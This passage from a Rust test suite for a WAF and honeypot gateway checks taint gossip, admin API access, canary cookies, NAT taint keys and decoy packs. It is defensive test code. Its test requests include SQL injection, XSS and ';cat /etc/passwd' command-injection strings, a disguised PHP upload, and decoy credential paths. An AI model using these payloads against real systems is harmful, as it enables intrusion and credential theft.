        "tampered/stale gossip packets must never poison taint table"
    );

    // Clearing the IP on node A must propagate ClearIp to node B too.
    assert_eq!(taint_a.clear_ip(attacker, None), 1);
    let mut cleared = false;
    for _ in 0..50 {
        if taint_b
            .lookup(attacker, 0, TaintScope::Gateway, false, Instant::now())
            .is_none()
        {
            cleared = true;
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(cleared, "ClearIp gossip must clear attacker on node B");

    let _ = stop_tx.send(true);
    let _ = tokio::join!(task_a, task_b);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn live_admin_api_taint_list_clear_xdp_unban_and_forensic_events() {
    use crate::defense::evaluate;
    use crate::runtime::http::{Handler, Session as ServerSession};
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    // 1. Mock XDP Unix socket ban server recording POST /v1/bans and DELETE /v1/bans.
    let dir = tempfile::tempdir().unwrap();
    let sock_path = dir.path().join("ban.sock");
    let unix_listener = tokio::net::UnixListener::bind(&sock_path).unwrap();
    let xdp_ops: Arc<std::sync::Mutex<Vec<(String, String)>>> = Default::default();
    let xdp_ops_srv = xdp_ops.clone();
    let xdp_srv = tokio::spawn(async move {
        while let Ok((mut s, _)) = unix_listener.accept().await {
            let mut raw = Vec::new();
            let mut buf = [0u8; 1024];
            let deadline = tokio::time::Instant::now() + Duration::from_secs(2);
            while tokio::time::Instant::now() < deadline {
                let Ok(Ok(n)) =
                    tokio::time::timeout(Duration::from_millis(100), s.read(&mut buf)).await
                else {
                    break;
                };
                if n == 0 {
                    break;
                }
                raw.extend_from_slice(&buf[..n]);
                if let Some(pos) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                    let head = String::from_utf8_lossy(&raw[..pos]);
                    let cl: usize = head
                        .lines()
                        .find_map(|l| {
                            let (k, v) = l.split_once(':')?;
                            k.eq_ignore_ascii_case("content-length")
                                .then(|| v.trim().parse().ok())
                                .flatten()
                        })
                        .unwrap_or(0);
                    if raw.len() >= pos + 4 + cl {
                        break;
                    }
                }
            }
            let txt = String::from_utf8_lossy(&raw).into_owned();
            let first = txt.lines().next().unwrap_or("").to_owned();
            let body = txt.split("\r\n\r\n").nth(1).unwrap_or("").to_owned();
            xdp_ops_srv.lock().unwrap().push((first, body));
            let _ = s
                .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\n{}")
                .await;
        }
    });

    // 2. Shared runtime state with read-only & writer admin bearer tokens + mock BanClient.
    let snap = crate::model::RuntimeSnapshot::empty(vec![]);
    let mut shared = (*crate::runtime::Shared::for_test(snap)).preview();
    let (ban_client, ban_rx, ban_path) = crate::xdp::handoff::BanClient::spawn(Some(sock_path));
    tokio::spawn(crate::xdp::handoff::BanClient::run_dispatcher(
        ban_path.unwrap(),
        ban_rx.unwrap(),
    ));
    shared.ban_client = ban_client;
    let shared = Arc::new(shared);

    let read_token = "rgnix-read-token-0123456789abcdef0123456789";
    let write_token = "rgnix-write-token-0123456789abcdef0123456789";
    let read_file = dir.path().join("read.tok");
    let write_file = dir.path().join("write.tok");
    std::fs::write(&read_file, read_token).unwrap();
    std::fs::write(&write_file, write_token).unwrap();
    let creds = crate::diagnostics::auth::Credentials::load(&crate::diagnostics::Options {
        admin_token_file: Some(write_file.clone()),
        admin_read_token_file: Some(read_file.clone()),
        ..Default::default()
    })
    .unwrap();
    shared
        .controls
        .active
        .store(Arc::new(crate::controls::State {
            credentials: creds,
            tenant_policy: None,
            digest: shared.controls.active.load().digest.clone(),
            metrics: Default::default(),
        }));

    // Seed taint entry + redacted forensic event.
    let fp_ip: IpAddr = "198.51.100.77".parse().unwrap();
    shared.taint.record(
        fp_ip,
        0,
        TaintScope::Gateway,
        30,
        TaintLevel::Banned,
        10,
        25,
        Duration::from_secs(600),
        "sqli",
        Instant::now(),
    );
    let pol = full_owasp_policy(DefenseMode::Enforce);
    let compiled = pol.compile(Some("hp:80".into()), None).unwrap();
    let mut req = make_req_raw(
        "198.51.100.77",
        "GET",
        "/api/search",
        "q=1'+UNION+SELECT+1,2--",
        &[("authorization", "Bearer super-secret-jwt-value")],
        None,
    );
    req.host = "app.test".into();
    let v = evaluate(
        &compiled,
        "prod/api",
        &req,
        Some("/api/search?q=1'+UNION+SELECT+1,2--"),
        &shared.taint,
        Instant::now(),
    );
    shared
        .forensic_ring
        .push(crate::defense::forensic::build_forensic_event(
            "prod/api",
            &req,
            &v,
            &pol.forensic,
        ));

    // 3. Spin up Admin HTTP server on loopback.
    let admin = Arc::new(crate::diagnostics::Admin {
        shared: shared.clone(),
        audit: shared.audit.clone(),
        extension: None,
    });
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let srv = tokio::spawn(async move {
        while let Ok((stream, _)) = listener.accept().await {
            let admin = admin.clone();
            tokio::spawn(async move {
                let svc =
                    hyper::service::service_fn(move |req: http::Request<hyper::body::Incoming>| {
                        let admin = admin.clone();
                        async move {
                            let mut session = ServerSession::from_request(req);
                            let (parts, body) = admin.response(&mut session).await.into_parts();
                            Ok::<_, std::convert::Infallible>(http::Response::from_parts(
                                parts,
                                http_body_util::Full::new(bytes::Bytes::from(body)),
                            ))
                        }
                    });
                let _ = hyper::server::conn::http1::Builder::new()
                    .serve_connection(hyper_util::rt::TokioIo::new(stream), svc)
                    .await;
            });
        }
    });
    let admin_url = format!("http://{addr}");

    // Read-only token can list taint entries & query redacted forensic events.
    let listed = cli::admin_taint_list(&admin_url, Some(&read_file), None, 50).unwrap();
    assert_eq!(listed["entries"].as_array().unwrap().len(), 1);
    assert_eq!(listed["entries"][0]["ip"], "198.51.100.77");
    assert_eq!(listed["entries"][0]["level"], "banned");

    let events = cli::admin_defense_events(
        &admin_url,
        Some(&read_file),
        None,
        20,
        Some("prod/api"),
        None,
        Some("198.51.100.77"),
    )
    .unwrap();
    assert_eq!(events["count"], 1);
    let hdrs = events["events"][0]["headers"].as_str().unwrap();
    assert!(
        hdrs.contains("[REDACTED]"),
        "Authorization must be redacted"
    );
    assert!(!hdrs.contains("super-secret-jwt-value"));

    // Read-only token is FORBIDDEN (403) from clearing taint entries.
    assert!(
        cli::admin_taint_clear(
            &admin_url,
            Some(&read_file),
            None,
            Some("198.51.100.77"),
            None,
            false
        )
        .is_err()
    );

    // MCP read-only mode can call rgnix_defense_events and rgnix_defense_taint_list with server-pinned admin policy, NOT clear.
    let ro_policy = agent::McpPolicy {
        guard: WriteGuard::default(),
        admin_url: Some(admin_url.clone()),
        admin_token_file: Some(read_file.clone()),
        ..Default::default()
    };
    let mcp_ev = agent::handle_mcp_message_with_policy(
        &json!({
            "jsonrpc": "2.0",
            "id": 10,
            "method": "tools/call",
            "params": {
                "name": "rgnix_defense_events",
                "arguments": { "admin_url": admin_url, "token_file": read_file.to_str().unwrap() }
            }
        }),
        &ro_policy,
    )
    .unwrap();
    assert_eq!(mcp_ev["result"]["isError"], false);

    // MCP write-enabled mode clears the IP -> local taint removed + XDP DELETE /v1/bans dispatched.
    let rw_policy = agent::McpPolicy {
        guard: WriteGuard::cli_default(false, None),
        admin_url: Some(admin_url.clone()),
        admin_token_file: Some(write_file.clone()),
        ..Default::default()
    };
    let mcp_clr = agent::handle_mcp_message_with_policy(
        &json!({
            "jsonrpc": "2.0",
            "id": 11,
            "method": "tools/call",
            "params": {
                "name": "rgnix_defense_taint_clear",
                "arguments": {
                    "admin_url": admin_url,
                    "token_file": write_file.to_str().unwrap(),
                    "ip": "198.51.100.77",
                    "reason": "verified false positive customer NAT"
                }
            }
        }),
        &rw_policy,
    )
    .unwrap();
    assert_eq!(mcp_clr["result"]["isError"], false);
    let clr_json = mcp_json(&mcp_clr);
    assert_eq!(clr_json["cleared"], 1);
    assert_eq!(clr_json["xdp_unban_sent"], true);
    assert!(
        shared
            .taint
            .lookup(fp_ip, 0, TaintScope::Gateway, false, Instant::now())
            .is_none()
    );

    // Verify XDP socket received DELETE /v1/bans with 198.51.100.77/32.
    let mut got_delete = false;
    for _ in 0..40 {
        if xdp_ops.lock().unwrap().iter().any(|(head, body)| {
            head.starts_with("DELETE /v1/bans") && body.contains("198.51.100.77/32")
        }) {
            got_delete = true;
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(
        got_delete,
        "XDP socket must receive DELETE /v1/bans on untaint"
    );

    srv.abort();
    xdp_srv.abort();
}

#[test]
fn canary_rules_ruleset_observe_sampling_and_expires_at() {
    use crate::defense::evaluate_at;

    let now_u = 1_800_000_000u64;
    let exp_iso = "2027-01-15T08:00:00Z"; // > now_u (~1800000000)
    let exp_ts = crate::defense::waf::parse_rfc3339_unix(exp_iso).unwrap();

    // 1. Canary custom rule (`mode: observe`) logs hit without blocking or tainting under Enforce.
    let mut pol = full_owasp_policy(DefenseMode::Enforce);
    pol.waf.custom_rules.push(CustomRuleSpec {
        id: "canary-0day".into(),
        targets: vec!["query".into()],
        pattern: "canary_probe_xyz".into(),
        score: 25,
        severity: Severity::Critical,
        case_insensitive: true,
        action: Some("block".into()),
        mode: Some(DefenseMode::Observe),
        sample_percent: 100,
        expires_at: Some(exp_iso.into()),
    });
    pol.waf.exclusions.push(ExclusionSpec {
        path_prefix: Some("/api/legacy".into()),
        target: Some("query".into()),
        rulesets: vec!["sqli".into()],
        rule_ids: vec![],
        skip_body: false,
        expires_at: Some(exp_iso.into()),
    });
    let compiled = pol.compile(Some("hp:80".into()), None).unwrap();
    let tt = TaintTable::new(64);
    let ip: IpAddr = "198.51.100.12".parse().unwrap();

    // Before expiry: canary custom rule observes (does NOT block, does NOT taint).
    let req_canary = make_req_raw(
        "198.51.100.12",
        "GET",
        "/api/v1/items",
        "x=canary_probe_xyz",
        &[],
        None,
    );
    let v_obs = evaluate_at(
        &compiled,
        "r1",
        &req_canary,
        None,
        &tt,
        Instant::now(),
        exp_ts - 60,
    );
    assert_eq!(v_obs.effective_action, DefenseAction::Observe);
    assert!(v_obs.hits.iter().any(|h| h.id == "canary-0day"));
    assert!(v_obs.forensic_triggered);
    assert!(
        tt.lookup(ip, 0, TaintScope::Gateway, false, Instant::now())
            .is_none(),
        "canary observe rule must not taint client IP"
    );

    // After expiry: custom rule automatically stops firing!
    let v_exp = evaluate_at(
        &compiled,
        "r1",
        &req_canary,
        None,
        &tt,
        Instant::now(),
        exp_ts + 1,
    );
    assert_eq!(v_exp.effective_action, DefenseAction::Allow);
    assert!(v_exp.hits.is_empty());

    // Exclusion expiresAt: before expiry `/api/legacy?q=1' OR 1=1--` is excluded; after expiry it is caught!
    let req_ex = make_req_raw(
        "198.51.100.13",
        "GET",
        "/api/legacy",
        "q=1' OR 1=1--",
        &[],
        None,
    );
    let v_ex_before = evaluate_at(
        &compiled,
        "r1",
        &req_ex,
        None,
        &TaintTable::new(64),
        Instant::now(),
        exp_ts - 60,
    );
    assert!(
        !v_ex_before.hits.iter().any(|h| h.ruleset == "sqli"),
        "active exclusion must suppress sqli on arg:q"
    );
    let v_ex_after = evaluate_at(
        &compiled,
        "r1",
        &req_ex,
        None,
        &TaintTable::new(64),
        Instant::now(),
        exp_ts + 1,
    );
    assert!(
        v_ex_after.hits.iter().any(|h| h.ruleset == "sqli"),
        "expired exclusion must stop suppressing sqli"
    );

    // 2. Deterministic samplePercent=50 splits traffic cleanly and samplePercent=0 never fires.
    let mut pol_samp = full_owasp_policy(DefenseMode::Enforce);
    pol_samp.waf.custom_rules.push(CustomRuleSpec {
        id: "samp-50".into(),
        targets: vec!["path".into()],
        pattern: "probe_sample".into(),
        score: 20,
        mode: Some(DefenseMode::Observe),
        sample_percent: 50,
        ..Default::default()
    });
    let comp_samp = pol_samp.compile(None, None).unwrap();
    let mut hits = 0usize;
    for i in 0..200 {
        let req = make_req_raw(
            &format!("198.51.100.{}", (i % 200) + 1),
            "GET",
            &format!("/probe_sample/{i}"),
            "",
            &[],
            None,
        );
        if !evaluate_at(
            &comp_samp,
            "r1",
            &req,
            None,
            &TaintTable::new(64),
            Instant::now(),
            now_u,
        )
        .hits
        .is_empty()
        {
            hits += 1;
        }
    }
    assert!(
        (60..=140).contains(&hits),
        "50% sampling should hit ~100/200 requests, got {hits}"
    );

    // 3. Per-ruleset `ruleset_modes`: sqli in observe while xss still enforces!
    let mut pol_rm = full_owasp_policy(DefenseMode::Enforce);
    pol_rm
        .waf
        .ruleset_modes
        .insert("sqli".into(), DefenseMode::Observe);
    let comp_rm = pol_rm.compile(Some("hp:80".into()), None).unwrap();
    let sqli_v = eval_once(
        &comp_rm,
        &req_get("198.51.100.20", "/items", "id=1'+UNION+SELECT+1--"),
    );
    assert_eq!(sqli_v.effective_action, DefenseAction::Observe);
    assert!(sqli_v.hits.iter().any(|h| h.ruleset == "sqli"));
    let xss_v = eval_once(
        &comp_rm,
        &req_get("198.51.100.21", "/items", "q=<script>alert(1)</script>"),
    );
    assert!(xss_v.effective_action.is_intervening());

    // 4. Downgrade guard catches weakening rulesetModes, samplePercent, expiresAt, decoyPacks, responseFeedback, noXdpBanCidrs.
    let mut base = full_owasp_policy(DefenseMode::Enforce);
    base.taint.response_feedback.enabled = true;
    base.deception.decoy_packs = vec!["cloud-creds".into(), "git-devops".into()];
    base.waf.custom_rules.push(CustomRuleSpec {
        id: "r-lock".into(),
        targets: vec!["all".into()],
        pattern: "bad_sig".into(),
        score: 20,
        sample_percent: 100,
        ..Default::default()
    });
    for mut_idx in 0..6 {
        let mut after = base.clone();
        match mut_idx {
            0 => {
                after
                    .waf
                    .ruleset_modes
                    .insert("sqli".into(), DefenseMode::Observe);
            }
            1 => after.waf.custom_rules[0].sample_percent = 50,
            2 => after.waf.custom_rules[0].expires_at = Some(exp_iso.into()),
            3 => {
                after.deception.decoy_packs.pop();
            }
            4 => after.taint.response_feedback.enabled = false,
            _ => after.taint.no_xdp_ban_cidrs.push("100.64.0.0/10".into()),
        }
        let d = cli::diff_policies(&base, &after);
        assert!(
            d.is_downgrade,
            "mutation {mut_idx} must be flagged as downgrade"
        );
    }
}

#[test]
fn multi_doc_yaml_verify_inspect_and_minimal_exclusion_suggestion() {
    // 1. Real multi-doc example file (ReferenceGrant + Gateway SecurityPolicy + Route SecurityPolicy + RBAC Role).
    let example_path = std::path::Path::new("examples/security-policy-waf-honeypot.yaml");
    let manifest = cli::load_policy_manifest(example_path).unwrap();
    assert_eq!(manifest.policies.len(), 2);
    assert_eq!(manifest.reference_grants.len(), 1);
    assert!(manifest.ignored_kinds.iter().any(|k| k == "Role"));

    let rep = cli::verify_manifest(&manifest, None, &[], &[]);
    assert!(
        rep.ok,
        "example multi-doc manifest must verify cleanly: {:?}",
        rep.diagnostics
    );
    assert_eq!(rep.policies_verified.len(), 2);

    let inspected = cli::inspect_file(example_path, None).unwrap();
    assert_eq!(inspected["kind"], "MultiDocumentSecurityPolicyBundle");
    assert_eq!(inspected["count"], 2);

    // 2. Multi-doc bundle with Route trying to weaken locked Gateway must fail verification.
    let bad_multi = r#"
apiVersion: rgnix.io/v1beta1
kind: SecurityPolicy
metadata: { name: gw, namespace: edge }
spec:
  targetRefs: [{ kind: Gateway, name: edge }]
  locked: true
  mode: enforce
  waf: { rulesets: [sqli, xss] }
---
apiVersion: rgnix.io/v1beta1
kind: SecurityPolicy
metadata: { name: rt, namespace: edge }
spec:
  targetRefs: [{ kind: HTTPRoute, name: app }]
  mode: observe
"#;
    let bad_m = cli::parse_policy_documents(bad_multi).unwrap();
    let bad_rep = cli::verify_manifest(&bad_m, None, &[], &[]);
    assert!(!bad_rep.ok);
    assert!(
        bad_rep
            .diagnostics
            .iter()
            .any(|d| d.contains("PolicyLocked")),
        "expected PolicyLocked diagnostic: {:?}",
        bad_rep.diagnostics
    );

    // 3. Minimal exclusion auto-suggestion heals a benign false positive without weakening attacks!
    let mut pol = full_owasp_policy(DefenseMode::Enforce);
    pol.waf.thresholds.block = 8;
    let benign = vec![cli::CorpusSample {
        name: "rich-text-editor".into(),
        method: "POST".into(),
        path: "/api/v1/articles".into(),
        headers: BTreeMap::from([("content-type".into(), "application/json".into())]),
        body: r#"{"title":"Guide","body_html":"<script>console.log('demo')</script>"}"#.into(),
        ..Default::default()
    }];
    let attacks = vec![cli::CorpusSample {
        name: "sqli-attack".into(),
        method: "GET".into(),
        path: "/api/v1/articles?id=1'+UNION+SELECT+1,2--".into(),
        ..Default::default()
    }];
    let fp_rep = cli::verify_policy(&pol, None, &benign, &attacks);
    assert!(!fp_rep.ok);
    assert_eq!(fp_rep.false_positives, 1);
    assert_eq!(fp_rep.suggested_exclusions.len(), 1);
    let sug = &fp_rep.suggested_exclusions[0];
    assert_eq!(sug.path_prefix.as_deref(), Some("/api/v1/articles"));
    assert_eq!(sug.target.as_deref(), Some("json:/body_html"));
    assert!(!sug.rule_ids.is_empty());

    // Applying the suggested minimal exclusion makes benign pass AND keeps attack blocked!
    pol.waf.exclusions.push(sug.clone());
    let healed = cli::verify_policy(&pol, None, &benign, &attacks);
    assert!(
        healed.ok,
        "suggested exclusion should heal FP: {:?}",
        healed.diagnostics
    );
    assert_eq!(healed.false_positives, 0);
    assert_eq!(healed.attacks_detected, 1);
}

#[test]
fn stateless_hmac_canary_cookie_tracks_attacker_across_ips() {
    use crate::defense::evaluate_at;

    let now_u = 1_800_000_000u64;
    let cluster_key = [0x99u8; 32];
    let mut pol = full_owasp_policy(DefenseMode::Enforce);
    pol.deception.decoy_packs = vec!["cloud-creds".into()];
    let compiled = pol.compile(Some("honeypot:8080".into()), None).unwrap();
    let tt = TaintTable::with_cluster_key(128, cluster_key);

    // 1. Attacker from IP A hits /.env decoy -> receives HMAC-signed rgnix_canary cookie.
    let mut v_decoy = evaluate_at(
        &compiled,
        "r1",
        &make_req_raw("198.51.100.10", "GET", "/.env", "", &[], None),
        None,
        &tt,
        Instant::now(),
        now_u,
    );
    assert_eq!(v_decoy.effective_action, DefenseAction::Decoy);
    let reply = v_decoy.take_decoy_reply().expect("decoy reply");
    let set_cookie = reply
        .headers
        .iter()
        .find(|(k, _, _)| k.eq_ignore_ascii_case("set-cookie"))
        .map(|(_, v, _)| v.clone())
        .expect("canary set-cookie");
    let cookie_kv = set_cookie.split(';').next().unwrap().to_owned();
    assert!(cookie_kv.starts_with("rgnix_canary=cnry_"));

    // 2. Attacker rotates to brand-new IP B and sends a completely CLEAN request carrying the canary cookie.
    let v_new_ip = evaluate_at(
        &compiled,
        "r1",
        &make_req_raw(
            "203.0.113.99",
            "GET",
            "/api/v1/orders",
            "",
            &[("cookie", &cookie_kv)],
            None,
        ),
        None,
        &tt,
        Instant::now(),
        now_u + 120,
    );
    assert_eq!(v_new_ip.effective_action, DefenseAction::Honeypot);
    assert!(v_new_ip.was_trapped);
    assert!(v_new_ip.tags.contains("canary"));
    assert!(v_new_ip.tags.contains("trapped"));
    // New IP B must now be tainted in TaintTable too (even if attacker drops the cookie next!).
    let new_ip: IpAddr = "203.0.113.99".parse().unwrap();
    assert_eq!(
        tt.lookup(new_ip, 0, TaintScope::Gateway, false, Instant::now())
            .unwrap()
            .level,
        TaintLevel::Trapped
    );

    // 3. Forged canary cookie (tampered hex char) from innocent IP C must NOT trap.
    let mut forged = cookie_kv.clone();
    let last = forged.pop().unwrap();
    forged.push(if last == '0' { '1' } else { '0' });
    let v_forged = evaluate_at(
        &compiled,
        "r1",
        &make_req_raw(
            "203.0.113.100",
            "GET",
            "/api/v1/orders",
            "",
            &[("cookie", &forged)],
            None,
        ),
        None,
        &tt,
        Instant::now(),
        now_u + 120,
    );
    assert_eq!(v_forged.effective_action, DefenseAction::Allow);
    assert!(!v_forged.was_trapped);
}

#[test]
fn nat_composite_taint_keys_no_xdp_ban_cidrs_and_response_feedback() {
    use crate::defense::evaluate;
    use crate::defense::taint::{FeedbackTrigger, ResponseFeedbackTracker, TaintKeyMode};

    // 1. Shared NAT IP with `keyMode: ip_ua` isolates attacker UA from benign user behind same NAT!
    let mut pol = full_owasp_policy(DefenseMode::Enforce);
    pol.taint.key_mode = TaintKeyMode::IpUa;
    pol.taint.xdp_ban.enabled = true;
    pol.taint.no_xdp_ban_cidrs = vec!["198.51.100.0/24".into()];
    pol.taint.ban_score = 15;
    let compiled = pol.compile(Some("hp:80".into()), None).unwrap();
    let tt = TaintTable::new(128);

    // Attacker behind NAT IP 198.51.100.5 triggers SQLi+RCE (Banned), yet NO XDP ban emitted (NAT protected!).
    let v_atk = evaluate(
        &compiled,
        "r1",
        &make_req_raw(
            "198.51.100.5",
            "GET",
            "/api/items",
            "id=1'+UNION+SELECT+1--&cmd=;cat+/etc/passwd",
            &[("user-agent", "EvilBot/1.0")],
            None,
        ),
        None,
        &tt,
        Instant::now(),
    );
    assert_eq!(v_atk.effective_action, DefenseAction::Block);
    assert_eq!(v_atk.taint_level, TaintLevel::Banned);
    assert!(
        !v_atk.should_emit_xdp_ban,
        "NAT CIDR in noXdpBanCidrs must suppress host-wide XDP ban"
    );

    // Benign colleague behind the EXACT SAME NAT IP 198.51.100.5 with Mozilla UA is NOT blocked!
    let v_benign = evaluate(
        &compiled,
        "r1",
        &make_req_raw(
            "198.51.100.5",
            "GET",
            "/api/items",
            "page=1",
            &[("user-agent", "Mozilla/5.0 Chrome/130.0")],
            None,
        ),
        None,
        &tt,
        Instant::now(),
    );
    assert_eq!(v_benign.effective_action, DefenseAction::Allow);

    // Attacker OUTSIDE noXdpBanCidrs DOES emit XDP ban!
    let v_ext = evaluate(
        &compiled,
        "r1",
        &make_req_raw(
            "203.0.113.88",
            "GET",
            "/api/items",
            "id=1'+UNION+SELECT+1--&cmd=;cat+/etc/passwd",
            &[("user-agent", "EvilBot/1.0")],
            None,
        ),
        None,
        &tt,
        Instant::now(),
    );
    assert!(v_ext.should_emit_xdp_ban);

    // 2. Cookie key mode tracks session cookie across IP hops.
    let mut pol_ck = full_owasp_policy(DefenseMode::Enforce);
    pol_ck.taint.key_mode = TaintKeyMode::Cookie;
    pol_ck.taint.key_cookie = Some("sid".into());
    pol_ck.deception.decoy_packs = vec!["git-devops".into()];
    let comp_ck = pol_ck.compile(Some("hp:80".into()), None).unwrap();
    let tt_ck = TaintTable::new(128);
    let _ = evaluate(
        &comp_ck,
        "r1",
        &make_req_raw(
            "198.51.100.2",
            "GET",
            "/.git/config",
            "",
            &[("cookie", "sid=attacker-sess")],
            None,
        ),
        None,
        &tt_ck,
        Instant::now(),
    );
    let v_hop = evaluate(
        &comp_ck,
        "r1",
        &make_req_raw(
            "203.0.113.77",
            "GET",
            "/api/orders",
            "",
            &[("cookie", "sid=attacker-sess")],
            None,
        ),
        None,
        &tt_ck,
        Instant::now(),
    );
    assert_eq!(v_hop.effective_action, DefenseAction::Honeypot);

    // 3. Response-phase 404 directory scan & 401/403 auth bruteforce feedback tracker.
    let tracker = ResponseFeedbackTracker::default();
    let scan_ip: IpAddr = "203.0.113.66".parse().unwrap();
    let t0 = Instant::now();
    for i in 0..19 {
        assert_eq!(
            tracker.observe(
                TaintScope::Gateway,
                0,
                scan_ip,
                404,
                Duration::from_secs(60),
                20,
                5,
                t0 + Duration::from_millis(i),
            ),
            None
        );
    }
    assert_eq!(
        tracker.observe(
            TaintScope::Gateway,
            0,
            scan_ip,
            404,
            Duration::from_secs(60),
            20,
            5,
            t0 + Duration::from_millis(20),
        ),
        Some(FeedbackTrigger::NotFoundBurst)
    );
    for i in 0..4 {
        assert_eq!(
            tracker.observe(
                TaintScope::Gateway,
                0,
                scan_ip,
                401,
                Duration::from_secs(60),
                20,
                5,
                t0 + Duration::from_millis(i),
            ),
            None
        );
    }
    assert_eq!(
        tracker.observe(
            TaintScope::Gateway,
            0,
            scan_ip,
            403,
            Duration::from_secs(60),
            20,
            5,
            t0 + Duration::from_millis(5),
        ),
        Some(FeedbackTrigger::AuthFailBurst)
    );
}

#[test]
fn expanded_waf_json_keys_depth_overflow_multipart_upload_grpc_and_decoy_packs() {
    let mut pol = full_owasp_policy(DefenseMode::Enforce);
    pol.waf.paranoia_level = 2;
    pol.deception.decoy_packs = crate::defense::deception::ALL_DECOY_PACKS
        .iter()
        .map(|s| (*s).to_owned())
        .collect();
    let compiled = pol.compile(Some("hp:80".into()), None).unwrap();

    // 1. SQLi hidden inside a JSON object KEY (not value).
    let v_jk = eval_once(
        &compiled,
        &req_post(
            "198.51.100.31",
            "/api/v1/filter",
            "application/json",
            br#"{"1' UNION SELECT password FROM users--": "benign"}"#,
        ),
    );
    assert!(
        v_jk.hits
            .iter()
            .any(|h| h.field.starts_with("json_key:") && h.ruleset == "sqli"),
        "JSON object key SQLi must be detected: {:?}",
        v_jk.hits
    );

    // 2. Deeply nested JSON (> 16 levels) triggers PL2 WAF-EVASION-002 json_depth_overflow.
    let deep = format!("{}1{}", "{\"a\":".repeat(20), "}".repeat(20));
    let v_deep = eval_once(
        &compiled,
        &req_post(
            "198.51.100.32",
            "/api/v1/filter",
            "application/json",
            deep.as_bytes(),
        ),
    );
    assert!(v_deep.tags.contains("json_depth_overflow"));
    assert!(v_deep.hits.iter().any(|h| h.id == "WAF-EVASION-002"));

    // 3. Multipart upload with dangerous double-extension & path traversal vs benign PDF.
    let mp_ct = "multipart/form-data; boundary=b1";
    let mp_evil = b"--b1\r\nContent-Disposition: form-data; name=\"file\"; filename=\"avatar.php.jpg\"\r\nContent-Type: image/jpeg\r\n\r\n<?php echo 1; ?>\r\n--b1--\r\n";
    let v_mp = eval_once(
        &compiled,
        &req_post("198.51.100.33", "/api/upload", mp_ct, mp_evil),
    );
    assert!(v_mp.tags.contains("upload"));
    assert!(v_mp.hits.iter().any(|h| h.id == "WAF-UPLOAD-001"));

    let mp_ok = b"--b1\r\nContent-Disposition: form-data; name=\"file\"; filename=\"report-2026.pdf\"\r\nContent-Type: application/pdf\r\n\r\n%PDF-1.7\r\n--b1--\r\n";
    let v_mp_ok = eval_once(
        &compiled,
        &req_post("198.51.100.34", "/api/upload", mp_ct, mp_ok),
    );
    assert_eq!(v_mp_ok.effective_action, DefenseAction::Allow);

    // 4. Binary application/grpc body is skipped cleanly by default (no binary protobuf FP).
    let grpc_bin = b"\x00\x00\x00\x00\x12\x0a\x10' OR 1=1--<script>";
    let v_grpc = eval_once(
        &compiled,
        &req_post(
            "198.51.100.35",
            "/orders.v1.OrderService/GetOrder",
            "application/grpc",
            grpc_bin,
        ),
    );
    assert_eq!(v_grpc.effective_action, DefenseAction::Allow);

    // 5. All 5 decoy packs trap their signature paths.
    for path in [
        "/.aws/credentials",
        "/.kube/config",
        "/.git/config",
        "/wp-login.php",
        "/actuator/env",
    ] {
        let v = eval_once(&compiled, &req_get("198.51.100.40", path, ""));
        assert_eq!(
            v.effective_action,
            DefenseAction::Decoy,
            "decoy pack path {path} must trigger Decoy"
        );
    }
}

#[test]
fn prop_inv_gossip_packet_roundtrip_and_hmac_tamper_resistance() {
    use crate::defense::gossip::{GOSSIP_PACKET_LEN, GossipEvent, decode_packet, encode_packet};
    use crate::defense::taint::IpKey;

    forall(
        "inv_gossip_packet_roundtrip_and_hmac_tamper_resistance",
        cases(256),
        |rng| {
            let op_kind = rng.range_u64(0, 3) as u8;
            let origin = rng.next_u64().max(2);
            let ts = 1_800_000_000 + rng.range_u64(0, 10_000);
            let flip_byte = rng.range_u64(0, (GOSSIP_PACKET_LEN - 1) as u64) as usize;
            let flip_bit = 1u8 << (rng.range_u64(0, 7) as u8);
            (op_kind, origin, (ts, flip_byte, flip_bit))
        },
        |&(op_kind, origin, (ts, flip_byte, flip_bit))| {
            let secret = [0x5au8; 32];
            let local_origin = 1u64;
            let ev = match op_kind {
                0 => GossipEvent::Record {
                    scope: TaintScope::Gateway,
                    route_hash: 0,
                    ip: IpKey::V4(0xc633_6401),
                    disc: 0xdead_beef_cafe_babe,
                    level: TaintLevel::Trapped,
                    score: 18,
                    ttl_secs: 1800,
                },
                1 => GossipEvent::Record {
                    scope: TaintScope::Route,
                    route_hash: 0x1234_5678_9abc_def0,
                    ip: IpKey::V6Prefix64(0x2001_0db8_0000_0001),
                    disc: 0,
                    level: TaintLevel::Banned,
                    score: 40,
                    ttl_secs: 900,
                },
                2 => GossipEvent::ClearIp {
                    ip: IpKey::V4(0xcb00_7105),
                    route_hash: Some(42),
                },
                _ => GossipEvent::ClearAll,
            };
            let pkt = encode_packet(&secret, origin, ts, ev);
            let decoded = decode_packet(&secret, local_origin, ts, &pkt)
                .map_err(|e| format!("valid packet rejected: {e:?}"))?;
            if decoded != ev {
                return Err(format!("roundtrip mismatch: {decoded:?} != {ev:?}"));
            }
            let mut tampered = pkt;
            tampered[flip_byte] ^= flip_bit;
            if decode_packet(&secret, local_origin, ts, &tampered).is_ok() {
                return Err(format!(
                    "bitflip at byte {flip_byte} mask {flip_bit:#x} bypassed HMAC!"
                ));
            }
            Ok(())
        },
    );
}

#[test]
fn prop_inv_canary_cookie_unforgeable_and_ttl_bounded() {
    use crate::defense::gossip::{sign_canary_token_with_nonce, verify_canary_token};

    forall(
        "inv_canary_cookie_unforgeable_and_ttl_bounded",
        cases(256),
        |rng| {
            let name = format!("cnry_{}", rng.ascii_string(b"abcdef0123456789", 2, 10));
            let ts = 1_800_000_000 + rng.range_u64(0, 100_000);
            let nonce = rng.next_u64();
            (name, ts, nonce)
        },
        |(name, ts, nonce)| {
            let secret = [0x33u8; 32];
            let wrong_secret = [0x34u8; 32];
            let tok = sign_canary_token_with_nonce(&secret, name, *ts, *nonce);
            if !verify_canary_token(&secret, name, &tok, *ts + 10, 600) {
                return Err(format!("valid canary token {tok:?} failed verify"));
            }
            if verify_canary_token(&wrong_secret, name, &tok, *ts + 10, 600) {
                return Err("canary token verified under wrong secret".into());
            }
            if verify_canary_token(&secret, "other_cookie", &tok, *ts + 10, 600) {
                return Err("canary token verified under different cookie name".into());
            }
